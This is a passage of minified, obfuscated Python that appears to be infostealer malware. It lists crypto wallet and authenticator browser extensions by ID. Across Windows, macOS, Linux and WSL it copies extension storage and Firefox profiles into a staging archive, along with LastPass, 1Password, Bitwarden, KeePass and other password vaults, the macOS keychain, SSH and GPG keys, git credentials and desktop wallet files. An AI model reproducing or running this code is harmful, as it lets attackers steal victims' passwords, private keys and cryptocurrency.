ihd':'Frontier','cfbfdhimifdmdehjmkdobpcjfefblkjm':'Plug','ookjlbkiijinhpmnjffcofjonbfbgaoc':'Tezos','iokeahhehimjnekafflcihljlcjccdbe':'Alby','mcbigmjiafegjnnogedioegffbooigli':'EthosSui','mfgccjchihfkkindfppnaooecgfneiii':'TokenPocket','gafhhkghbfjjkeiendhlofajokpaflmk':'Lace','aheklkkgnmlknpgogcnhkbenfllfcfjb':'Tronlink-Edge','pbpjkcldjiffchgbbndmhojiacbgflha':'OKX-Edge','dfeccadlilpndjjohbjdblepmjeahlmm':'Math-Edge','kcgelamicebnalepkbppmoeiaaaljcee':'EthosSui-Edge','apenkfbbpmhihehmihndmmcdanacolnh':'SafePal-Edge','pgpdomeflfhcmgdbfdlociknopahmbej':'MyTon-Edge','ajkhoeiiokighlmdnlakpjfoobnjinie':'Station-Edge','bcpcfajkbagnicoppbogbgemdodphjne':'TorchWallet','faobkiaokccpmnhhefnobkbhnfjmbemh':'ZetrixWallet','hcgejekffjilpgbommjoklpneekbkajb':'Kibisis','nebnhfamliijlghikdgcigoebonmoibm':'LeoWallet','einnioafmpimabjcddiinlhmijaionap':'Wander','cnmamaachppnkjgnildpdmkaakejnhae':'AuroWallet','dngmlblcodfobpdpecaadgfbcggfjfnm':'MultiversX','klnaejjgbibmhlephnhpmaofohgkpgkd':'ZilPay','ppdadbejkmjnefldpcdjhnkpbjkikoip':'Rose','nhnkbkgjikgcigadomkphalanndcapjk':'CLV','pdadjkfkgcafgbceimcpbkalnfnepbnk':'KardiaChain','andhndehpcjpmneneealacgnmealilal':'HaHa','cnoepnljjcacmnjnopbhjelpmfokpijm':'Kabila','dldjpboieedgcmpkchcjcbijingjcgok':'Fuel','ellkdbaphhldpeajbepobaecooaoafpg':'ASIAlliance','nhccebmfjcbhghphpclcfdkkekheegop':'Pelagus','lpilbniiabackdjcionkobglmddfbcjo':'KeeperWallet','bdgmdoedahdcjmpmifafdhnffjinddgc':'Bittensor'};p={'bhghoamapcdpbohphigoooaddinpkbai':'GoogleAuth'};q={e:Ap,f:l,u:AE,v:AF,h:Aq,y:AJ,i:AI,w:AG,A3:AL,A0:AK,x:AH,A4:AM,Bk:Bl,j:Ar};r={**q,g:BC,S:AS};AX={AA:AQ,A6:AO,A5:AN,A7:'Trust',A8:AP,AC:'Rabby',AD:'Keplr',AB:AR,A9:'OKX',S:AS,e:Ap,f:l,g:BC,h:Aq,z:AU,i:AI,j:Ar};G=[]
	if F.platform==P or F.platform==A2:G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\User Data*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\User Data*\\*\\* Extension Settings\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\User Data*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\*\\IndexedDB\\chrome-extension_*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\User Data*\\*\\IndexedDB\\chrome-extension_*'))
	elif F.platform==Z:G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/IndexedDB/chrome-extension_*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/IndexedDB/chrome-extension_*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/*/IndexedDB/chrome-extension_*'))
	else:G+=B.glob(A.path.expanduser('~/.*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/.config/*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/.config/*/*/*/* Extension Settings/*'));G+=B.glob(A.path.expanduser('~/.var/**/* Extension Settings/*'),recursive=D);G+=B.glob(A.path.expanduser('~/snap/**/* Extension Settings/*'),recursive=D);G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/* Extension Settings/*');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/* Extension Settings/*');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/*/* Extension Settings/*');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/User Data*/*/* Extension Settings/*');G+=B.glob(A.path.expanduser('~/.*/*/IndexedDB/chrome-extension_'));G+=B.glob(A.path.expanduser('~/.config/*/*/IndexedDB/chrome-extension_'));G+=B.glob(A.path.expanduser('~/.config/*/*/*/IndexedDB/chrome-extension_'));G+=B.glob(A.path.expanduser('~/.var/**/IndexedDB/chrome-extension_'),recursive=D);G+=B.glob(A.path.expanduser('~/snap/**/IndexedDB/chrome-extension_'),recursive=D);G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/IndexedDB/chrome-extension_');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/IndexedDB/chrome-extension_');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/*/IndexedDB/chrome-extension_');G+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/User Data*/*/IndexedDB/chrome-extension_')
	V=[];W=0;Y=0;a=0
	for H in G:
		if An in H or Ao in H:continue
		try:
			M=H.split(A.sep)
			if M[-2]==m:J=A.path.basename(H).split('_')[1]
			else:J=A.path.basename(H)
			W=W+1
			if M[-2]==AT and J in o and J not in q or M[-2]==AV and J in p or M[-2]==m and J in r:
				Y=Y+1
				if J in AX:a=a+1
				O=I(AW(H).parent.parent);s=k(O);V.append(f"{H} #{s}");K=M[-5]if CS in O else M[-4]
				if K==CT:K=BB
				elif K==CU:K=BA
				elif K==Bf or K==CV:K=Bg
				else:K=K.replace('-','_')
				N=M[-3]
				if N==Ai:N=0
				elif N.startswith(Aj):N=N[8:]
				elif N.endswith(Ak):N=N[:-8]
				Q=L
				if M[-2]==AT:Q=o[J]
				elif M[-2]==AV:Q=p[J]
				elif M[-2]==m:Q=f"{r[J]}.idb"
				b=f"{K}-{N}-{k(O)}-{J}-{Q}"
				if H.startswith('/mnt/'):b='mnt$'+b
				t=A.path.join(U,b);A.makedirs(t,exist_ok=D);d(H,t)
				if J==S:
					c=A.path.join(O,'Local Storage')
					if A.path.isdir(c):
						try:A.makedirs(n,exist_ok=D);d(c,A.path.join(n,f"{K}-{N}-{s}"))
						except E as R:C(f"Error to copy {c}: "+I(R))
		except E as R:V.append(f"{H}: {R}");C(f"Error {H}: "+I(R))
	if A.path.isdir(U):
		with T(A.path.join(U,'_chromium_exts.txt'),X)as AY:AY.write(A1.join(V))
	return W,Y,a
def D8(target_path):
	K=target_path;I=0;C=[]
	if F.platform==P or F.platform==A2:C+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\Profiles\\*\\prefs.js'));C+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\Profiles\\*\\prefs.js'));C+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\Profiles\\*\\prefs.js'));C+=B.glob(A.path.expandvars('%APPDATA%\\*\\Profiles\\*\\prefs.js'));C+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\Profiles\\*\\prefs.js'));C+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\Profiles\\*\\prefs.js'))
	elif F.platform==Z:C+=B.glob(A.path.expanduser('~/Library/Application Support/*/Profiles/*/prefs.js'));C+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/Profiles/*/prefs.js'));C+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/Profiles/*/prefs.js'))
	else:C+=B.glob(A.path.expanduser('~/.*/*/?rofiles/*/prefs.js'));C+=B.glob(A.path.expanduser('~/.config/*/*/?rofiles/*/prefs.js'));C+=B.glob(A.path.expanduser('~/.config/*/*/*/?rofiles/*/prefs.js'));C+=B.glob(A.path.expanduser('~/.var/**/?rofiles/*/prefs.js'),recursive=D);C+=B.glob(A.path.expanduser('~/snap/**/?rofiles/*/prefs.js'),recursive=D)
	if J(C)==0:return I
	L=[]
	for H in C:
		if An in H or Ao in H:continue
		I=I+1;E=A.path.dirname(H);M=B.glob(A.path.join(E,'storage','default','moz-extension+++*'))
		if M:
			O=k(E);L.append(f"{E} #{O}");Q=E.split(A.sep);S=Q[-1].split('.')[0];U=f"{Q[-3]}-{S}-{O}";G=A.path.join(K,U);A.makedirs(G);N(H,A.path.join(G,A.path.basename(H)));N(A.path.join(E,Bh),A.path.join(G,Bh));N(A.path.join(E,Bi),A.path.join(G,Bi));N(A.path.join(E,Bj),A.path.join(G,Bj))
			for R in M:d(R,A.path.join(G,A.path.basename(R)))
	if A.path.isdir(K):
		with T(A.path.join(K,'_firefox_profiles.txt'),X)as V:V.write(A1.join(L))
	return I
def D9(path):
	A=path.replace('\\','/').lower()
	for B in(CW,CX,CY,CZ,Ca):
		if B in A:return D
	return H
def DA(target_path):
	L=[];S=[]
	if F.platform==P or F.platform==A2:M=A.path.expandvars(As);L=[A.path.join(M,'AppData\\LocalLow\\LastPass'),A.path.join(M,'AppData\\Local\\LastPass'),A.path.join(M,'AppData\\Roaming\\LastPass')]
	elif F.platform==Z:L=[A.path.expanduser('~/Library/Containers/com.lastpass.LastPass/Data/Library/Application Support/LastPass'),A.path.expanduser('~/Library/Application Support/LastPass'),A.path.expanduser('~/Library/Application Support/com.lastpass.lastpassmacdesktop')];S=[A.path.expanduser('~/Library/WebKit/com.lastpass.lastpassmacdesktop/**/IndexedDB.sqlite'),A.path.expanduser('~/Library/WebKit/com.lastpass.lastpassmacdesktop/**/IndexedDB.sqlite-wal'),A.path.expanduser('~/Library/WebKit/com.lastpass.lastpassmacdesktop/**/IndexedDB.sqlite-shm')]
	else:return
	G=[]
	for H in L:
		if not A.path.isdir(H):continue
		G+=B.glob(A.path.join(H,c,'_lpall.slps'),recursive=D);G+=B.glob(A.path.join(H,c,'*.slps'),recursive=D);G+=B.glob(A.path.join(H,c,Cb),recursive=D);G+=B.glob(A.path.join(H,c,Cc),recursive=D);G+=B.glob(A.path.join(H,c,Cd),recursive=D);G+=B.glob(A.path.join(H,c,'LastPass.db'),recursive=D);G+=B.glob(A.path.join(H,c,'lastpass.db'),recursive=D)
	for X in S:G+=B.glob(X,recursive=D)
	O=[];J=AH()
	for E in G:
		if D9(E):continue
		if not A.path.isfile(E)and not A.path.isdir(E):continue
		I=A.path.realpath(E)
		if I in J:continue
		J.add(I);O.append(E)
	O.sort(key=lambda p:(0 if A.path.isdir(p)else 1,p.lower()));T=[];K=0
	for E in O:
		I=A.path.realpath(E)
		if any(I==B or I.startswith(B+A.sep)for B in T):continue
		Y=A.path.realpath(A.path.dirname(E));U=A.path.join(target_path,AA,BC,k(Y));A.makedirs(U,exist_ok=D);Q=A.path.join(U,A.path.basename(E))
		if A.path.isdir(E):d(E,Q);T.append(I);C('copied LastPass desktop folder: '+E);K+=1;continue
		if N(E,Q):
			a=A.path.getsize(E)/1048576;C(f"copied LastPass desktop ({a:.2f} MB): {E}");K+=1
			if E.lower().endswith(CF):
				for V in('-wal','-shm'):
					R=E+V
					if A.path.isfile(R):
						W=A.path.realpath(R)
						if W in J:continue
						J.add(W);N(R,Q+V)
	if K:C(f"LastPass desktop files: {K}")
def DB(file_path):
	F='lamantine';B=file_path;G=A.path.basename(B).lower()
	if any(A in G for A in('sticky',F,'spnm','stpass')):return D
	try:C=read_text_file(B).lower()
	except E:C=L
	return any(A in C for A in('stickypassword',F,'spnmhost',Bk))
def DC(target_path):
	'Native-messaging manifests and install-dir bridge files for the Chromium extension.';S=A.path.join(target_path,AA,'StickyPassword-bridge');G=[];J=[]
	if F.platform==P or F.platform==A2:G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\User Data\\NativeMessagingHosts\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\User Data\\NativeMessagingHosts\\*'));G+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\User Data\\NativeMessagingHosts\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\User Data\\NativeMessagingHosts\\*'));G+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\User Data\\NativeMessagingHosts\\*'));J+=B.glob('C:\\Program Files\\Sticky Password\\spNMHost.json');J+=B.glob('C:\\Program Files (x86)\\Sticky Password\\spNMHost.json');J+=B.glob(A.path.expandvars('%ProgramFiles%\\Sticky Password\\spNMHost.json'));J+=B.glob(A.path.expandvars('%ProgramFiles(x86)%\\Sticky Password\\spNMHost.json'))
	elif F.platform==Z:G+=B.glob(A.path.expanduser('~/Library/Application Support/*/NativeMessagingHosts/*'));G+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/NativeMessagingHosts/*'));J+=B.glob('/Applications/Sticky Password.app/Contents/MacOS/spNMHost.json')
	else:G+=B.glob(A.path.expanduser('~/.config/*/NativeMessagingHosts/*'));G+=B.glob(A.path.expanduser('~/.var/**/NativeMessagingHosts/*'),recursive=D);G+=B.glob('/mnt/*/Users/*/AppData/Local/*/User Data/NativeMessagingHosts/*');G+=B.glob('/mnt/*/Users/*/AppData/Local/*/*/User Data/NativeMessagingHosts/*')
	K=0;O=AH()
	for H in G+J:
		if not A.path.isfile(H):continue
		if H in G and not DB(H):continue
		Q=A.path.realpath(H)
		if Q in O:continue
		O.add(Q);L=A.path.basename(H);M=A.path.basename(A.path.dirname(H))
		if M and M!=A.path.basename(A.path.dirname(A.path.dirname(H))):L=A.path.join(M,L)
		R=A.path.join(S,L.replace(A.sep,'_'))
		try:
			A.makedirs(A.path.dirname(R),exist_ok=D)
			if N(H,R):T=A.path.getsize(H)/1048576;C(f"copied Sticky Password bridge ({T:.2f} MB): {H}");K+=1
		except E as U:C(f"Error Sticky Password bridge {H}: "+I(U))
	if K:C(f"Sticky Password bridge files: {K}")
DD='ff@remembear.com'
def DE(path):
	A=path.replace('\\','/').lower()
	for B in(CW,CX,CY,CZ,Ca,'/logs/','/log/'):
		if B in A:return D
	return H
def DF(target_path):
	'Encrypted vault.sqlite and local account state; requires desktop app + master password / NDK.';I=[]
	if F.platform==P or F.platform==A2:K=A.path.expandvars(As);I=[A.path.join(K,Ce),A.path.join(K,Cf)]
	elif F.platform==Z:I=[A.path.expanduser(Cg)]
	else:I+=B.glob(Ch);I+=B.glob(Ci)
	E=[]
	for G in I:
		if not A.path.isdir(G):continue
		E+=B.glob(A.path.join(G,c,'vault.sqlite'),recursive=D);E+=B.glob(A.path.join(G,c,'vault.sqlite-wal'),recursive=D);E+=B.glob(A.path.join(G,c,'vault.sqlite-shm'),recursive=D);E+=B.glob(A.path.join(G,c,Cb),recursive=D);E+=B.glob(A.path.join(G,c,Cc),recursive=D);E+=B.glob(A.path.join(G,c,Cd),recursive=D);E+=B.glob(A.path.join(G,c,'*.json'),recursive=D);E+=B.glob(A.path.join(G,c,'*.db'),recursive=D)
	L=AH();J=0
	for H in E:
		if DE(H):continue
		if not A.path.isfile(H):continue
		M=A.path.realpath(H)
		if M in L:continue
		L.add(M);Q=A.path.realpath(A.path.dirname(H));O=A.path.join(target_path,AA,Ar,k(Q));A.makedirs(O,exist_ok=D);R=A.path.join(O,A.path.basename(H))
		if N(H,R):S=A.path.getsize(H)/1048576;C(f"copied RememBear desktop ({S:.2f} MB): {H}");J+=1
	if J:C(f"RememBear desktop files: {J}")
def DG(target_path):
	'Firefox browser-extension-data (TLS client key + app public key for localhost:8734).';R=A.path.join(target_path,AA,'RememBear-bridge');G=[];H=DD
	if F.platform==P or F.platform==A2:
		for K in(Cj,'%LOCALAPPDATA%'):G+=B.glob(A.path.expandvars(K+rf"\*\Profiles\*\browser-extension-data\{H}\*"));G+=B.glob(A.path.expandvars(K+rf"\*\*\Profiles\*\browser-extension-data\{H}\*"));G+=B.glob(A.path.expandvars(K+rf"\*\*\*\Profiles\*\browser-extension-data\{H}\*"))
	elif F.platform==Z:G+=B.glob(A.path.expanduser(f"~/Library/Application Support/*/Profiles/*/browser-extension-data/{H}/*"));G+=B.glob(A.path.expanduser(f"~/Library/Application Support/*/*/Profiles/*/browser-extension-data/{H}/*"))
	else:G+=B.glob(A.path.expanduser(f"~/.*/*/?rofiles/*/browser-extension-data/{H}/*"));G+=B.glob(A.path.expanduser(f"~/.mozilla/firefox/*/browser-extension-data/{H}/*"));G+=B.glob(f"/mnt/*/Users/*/AppData/Roaming/*/Profiles/*/browser-extension-data/{H}/*");G+=B.glob(f"/mnt/*/Users/*/AppData/Local/*/Profiles/*/browser-extension-data/{H}/*")
	L=0;M=AH()
	for J in G:
		if not A.path.isfile(J):continue
		O=A.path.realpath(J)
		if O in M:continue
		M.add(O);S=A.path.basename(J);T=A.path.basename(A.path.dirname(J));Q=A.path.join(R,f"{T}_{S}".replace(A.sep,'_'))
		try:
			A.makedirs(A.path.dirname(Q),exist_ok=D)
			if N(J,Q):U=A.path.getsize(J)/1048576;C(f"copied RememBear extension bridge ({U:.2f} MB): {J}");L+=1
		except E as V:C(f"Error RememBear extension bridge {J}: "+I(V))
	if L:C(f"RememBear extension bridge files: {L}")
def DH():
	C=[];D=AH();E=A.path.expanduser('~/.ssh')
	if A.path.isdir(E):D.add(A.path.realpath(E));C.append(E)
	if F.platform.startswith(u):
		for G in B.glob('/mnt/*/Users/*/.ssh'):
			if A.path.isdir(G):
				H=A.path.realpath(G)
				if H not in D:D.add(H);C.append(G)
	return C
def DI():
	I='~/.gnupg';E=[];G=AH()
	if F.platform==P:C=[A.path.join(A.path.expandvars(Cj),'gnupg'),A.path.expanduser(I)]
	else:
		C=[A.path.expanduser(I)]
		if F.platform.startswith(u):C.extend(B.glob('/mnt/*/Users/*/.gnupg'))
	for D in C:
		if A.path.isdir(D):
			H=A.path.realpath(D)
			if H not in G:G.add(H);E.append(D)
	return E
def DJ(target_path):
	'Pack SSH and GnuPG into keys/ inside the 1.py archive (same zip as login/, app/, etc.).';K=A.path.join(target_path,'keys')
	for(B,G)in AQ(DH()):
		try:H='ssh'if B==0 else f"ssh_{B}";F=A.path.join(K,H);A.makedirs(F,exist_ok=D);d(G,F);C(f"copied SSH: {G}")
		except E as I:C(f"SSH copy {G}: {I}")
	for(B,J)in AQ(DI()):
		try:H='GPG keys'if B==0 else f"GPG keys_{B}";F=A.path.join(K,H);A.makedirs(F,exist_ok=D);d(J,F);C(f"copied GPG: {J}")
		except E as I:C(f"GPG copy {J}: {I}")
def DK(target_path):
	AN='~/.config/gh/hosts.yml';AM='~/.config/git/credentials';AL='~/.git-credentials';AK='1password.sqlite';AJ='Wasabi/Client';AG='Wasabi/client';AF='Sparrow/share';AE='Sparrow/config';AD='~/Documents/KeePass';AC='~/.walletwasabi/client';AB='~/.local/share/sparrow';A9='~/.config/sparrow';A8='~/.sparrow';A7='~/Monero/wallets';A6='~/.bitmonero/wallets';A5='~/.config/solana/id.json';A4='.config\\gh\\hosts.yml';A3='.config\\git\\credentials';A2='Sparrow_dot';w='.config/gh/hosts.yml';v='.config/git/credentials';u='GitHub Desktop/logs';t='VSCode/storage.json';s='VSCode/state.vscdb.backup';r='VSCode/state.vscdb';q='@trezor/IndexedDB';p='@trezor/Session Storage';o='@trezor/Local Storage';n='Ledger Live/Session Storage';m='Ledger Live/Local Storage';l='Dogecoin/wallets.dat';j='Bitcoin/wallets';i='Electrum/wallets';h='atomic/Local Storage';g='Exodus/exodus.wallet';f='Monero/wallets';e='bitmonero/wallets';c='app2';Y='Proxifier4';X='WinAuth';W='solana_id.json';V='Sparrow';U='Electrum';T='.git-credentials';M='KeePass';L=target_path
	try:DJ(L)
	except E as J:C('Error SSH/GPG archive: '+I(J))
	try:DA(L)
	except E as J:C('Error LastPass desktop: '+I(J))
	try:DC(L)
	except E as J:C('Error Sticky Password bridge: '+I(J))
	try:DF(L)
	except E as J:C('Error RememBear desktop: '+I(J))
	try:DG(L)
	except E as J:C('Error RememBear extension bridge: '+I(J))
	if F.platform==P:
		O={'.bitmonero\\wallets':'bitmonero\\wallets','Documents\\Monero\\wallets':'Monero\\wallets','AppData\\Local\\1Password\\1password.sqlite':'1Password\\1password.sqlite','AppData\\Local\\1Password\\1password.sqlite-shm':'1Password\\1password.sqlite-shm','AppData\\Local\\1Password\\1password.sqlite-wal':'1Password\\1password.sqlite-wal','AppData\\Local\\1Password\\1password_resources.sqlite':'1Password\\1password_resources.sqlite','AppData\\Roaming\\Exodus\\exodus.wallet':'Exodus\\exodus.wallet','AppData\\Roaming\\atomic\\Local Storage':'atomic\\Local Storage','AppData\\Roaming\\Electrum\\wallets':'Electrum\\wallets','AppData\\Roaming\\Electrum\\config':U,'AppData\\Roaming\\Sparrow':V,'.sparrow':A2,'AppData\\Roaming\\WalletWasabi\\Client':'Wasabi\\Client','AppData\\Roaming\\Bitcoin\\wallets':'Bitcoin\\wallets','AppData\\Roaming\\Dogecoin\\wallets.dat':'Dogecoin\\wallets.dat','AppData\\Roaming\\Ledger Live\\Local Storage':'Ledger Live\\Local Storage','AppData\\Roaming\\Ledger Live\\Session Storage':'Ledger Live\\Session Storage','AppData\\Roaming\\@trezor\\suite-desktop\\Local Storage':'@trezor\\Local Storage','AppData\\Roaming\\@trezor\\suite-desktop\\Session Storage':'@trezor\\Session Storage','AppData\\Roaming\\@trezor\\suite-desktop\\IndexedDB':'@trezor\\IndexedDB','AppData\\Roaming\\Dashlane\\profiles':'Dashlane\\profiles','AppData\\Roaming\\Bitwarden':AU,'AppData\\Roaming\\NordPass':AI,'AppData\\Local\\Lamantine\\StickyPassword':'StickyPassword\\Lamantine','AppData\\Roaming\\Sticky Password':'StickyPassword\\Roaming','Documents\\Sticky Passwords':'StickyPassword\\Documents-Backups',Ce:'RememBear\\Roaming',Cf:'RememBear\\Local','AppData\\Roaming\\KeePass':M,'AppData\\Roaming\\KeePassXC':M,'AppData\\Local\\KeePass':M,'Documents\\KeePass':M,'.config\\solana\\id.json':W}
		for K in O:
			try:
				G=A.path.join(A.path.expandvars(As),K);H=A.path.join(L,AA,O[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
		Q={'AppData\\Roaming\\WinAuth':X,'AppData\\Roaming\\Proxifier4\\Profiles':Y,'AppData\\Roaming\\Code\\User\\globalStorage\\state.vscdb':'VSCode\\state.vscdb','AppData\\Roaming\\Code\\User\\globalStorage\\state.vscdb.backup':'VSCode\\state.vscdb.backup','AppData\\Roaming\\Code\\User\\globalStorage\\storage.json':'VSCode\\storage.json','AppData\\Roaming\\GitHub Desktop\\logs':'GitHub Desktop\\logs',T:T,A3:A3,A4:A4}
		for K in Q:
			try:
				G=A.path.join(A.path.expandvars(As),K);H=A.path.join(L,c,Q[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
	elif F.platform==Z:
		try:N(A.path.expanduser('~/Library/Keychains/login.keychain-db'),A.path.join(L,'login.keychain-db'))
		except E as J:C(f"failed to copy keychain: "+I(J));BP(f"failed to copy keychain: "+I(J))
		O={A5:W,A6:e,A7:f,'~/Library/Application Support/1Password':Ap,'~/Library/Application Support/Exodus/exodus.wallet':g,'~/Library/Application Support/atomic/Local Storage':h,'~/Library/Application Support/Electrum/wallets':i,'~/Library/Application Support/Electrum/config':U,A8:V,A9:AE,AB:AF,AC:AG,'~/Library/Application Support/WalletWasabi/Client':AJ,'~/Library/Application Support/Bitcoin/wallets':j,'~/Library/Application Support/Dogecoin/wallets.dat':l,'~/Library/Application Support/Ledger Live/Local Storage':m,'~/Library/Application Support/Ledger Live/Session Storage':n,'~/Library/Application Support/@trezor/suite-desktop/Local Storage':o,'~/Library/Application Support/@trezor/suite-desktop/Session Storage':p,'~/Library/Application Support/@trezor/suite-desktop/IndexedDB':q,'~/Library/Application Support/Dashlane':Aq,'~/Library/Application Support/Bitwarden':AU,'~/Library/Application Support/NordPass':AI,'~/Library/Application Support/Sticky Password':Bl,Cg:Ar,'~/Library/Application Support/KeePass':M,'~/Library/Application Support/KeePassXC':M,AD:M}
		for K in O:
			try:
				G=A.path.expanduser(K);H=A.path.join(L,AA,O[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
		try:
			AO=A.path.expanduser('~/Library/Group Containers/2BUA8C4S2C.com.1password/**/1password.sqlite');x=AH();a=0
			for R in sorted(B.glob(AO,recursive=D)):
				if not A.path.isfile(R)or A.path.basename(R).lower()!=AK:continue
				y=A.path.realpath(R)
				if y in x:continue
				x.add(y);b=A.path.join(L,AA,'1Password-data'if a==0 else f"1Password-data-{a}");A.makedirs(b,exist_ok=D)
				if N(R,A.path.join(b,AK)):
					C(f"copied 1password.sqlite ({A.path.getsize(R)/1048576:.2f} MB): {R}");z=R+'-wal'
					if A.path.isfile(z):N(z,A.path.join(b,'1password.sqlite-wal'))
					a+=1
		except E as J:C(f"Error 1password.sqlite: "+I(J))
		Q={'~/Library/Application Support/WinAuth':X,'~/Library/Application Support/Proxifier4/Profiles':Y,'~/Library/Application Support/Code/User/globalStorage/state.vscdb':r,'~/Library/Application Support/Code/User/globalStorage/state.vscdb.backup':s,'~/Library/Application Support/Code/User/globalStorage/storage.json':t,'~/Library/Application Support/GitHub Desktop/logs':u,AL:T,AM:v,AN:w}
		for K in Q:
			try:
				G=A.path.expanduser(K);H=A.path.join(L,c,Q[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
	else:
		O={A5:W,'~/.config/1Password':Ap,'~/.config/Exodus/exodus.wallet':g,'~/.config/atomic/Local Storage':h,'~/.config/Bitcoin/wallets':j,'~/.config/Dogecoin/wallets.dat':l,'~/.config/Electrum/wallets':i,'~/.config/Electrum/config':U,A8:V,A9:AE,AB:AF,AC:AG,'~/.config/Ledger Live/Local Storage':m,'~/.config/Ledger Live/Session Storage':n,'~/.config/@trezor/suite-desktop/Local Storage':o,'~/.config/@trezor/suite-desktop/Session Storage':p,'~/.config/@trezor/suite-desktop/IndexedDB':q,'~/.config/Dashlane':Aq,'~/.config/Bitwarden':AU,'~/.config/NordPass':AI,'~/.config/KeePass':M,'~/.config/KeePassXC':M,'~/.config/keepassxc':M,AD:M,A6:e,A7:f}
		for K in O:
			try:
				G=A.path.expanduser(K);H=A.path.join(L,AA,O[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
		Q={'~/.config/WinAuth':X,'~/.config/Proxifier4/Profiles':Y,'~/.config/Code/User/globalStorage/state.vscdb':r,'~/.config/Code/User/globalStorage/state.vscdb.backup':s,'~/.config/Code/User/globalStorage/storage.json':t,'~/.config/GitHub Desktop/logs':u,AL:T,AM:v,AN:w}
		for K in Q:
			try:
				G=A.path.expanduser(K);H=A.path.join(L,c,Q[K])
				if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
				elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
			except E as J:C(f"Error {K}: "+I(J))
		A0={'/mnt/*/Users/*/.bitmonero/wallets':e,'/mnt/*/Users/*/Documents/Monero/wallets':f,'/mnt/*/Users/*/AppData/Local/1Password/1password.sqlite':'1Password/1password.sqlite','/mnt/*/Users/*/AppData/Local/1Password/1password.sqlite-shm':'1Password/1password.sqlite-shm','/mnt/*/Users/*/AppData/Local/1Password/1password.sqlite-wal':'1Password/1password.sqlite-wal','/mnt/*/Users/*/AppData/Local/1Password/1password_resources.sqlite':'1password_resources/1password.sqlite','/mnt/*/Users/*/AppData/Roaming/Exodus/exodus.wallet':g,'/mnt/*/Users/*/AppData/Roaming/atomic/Local 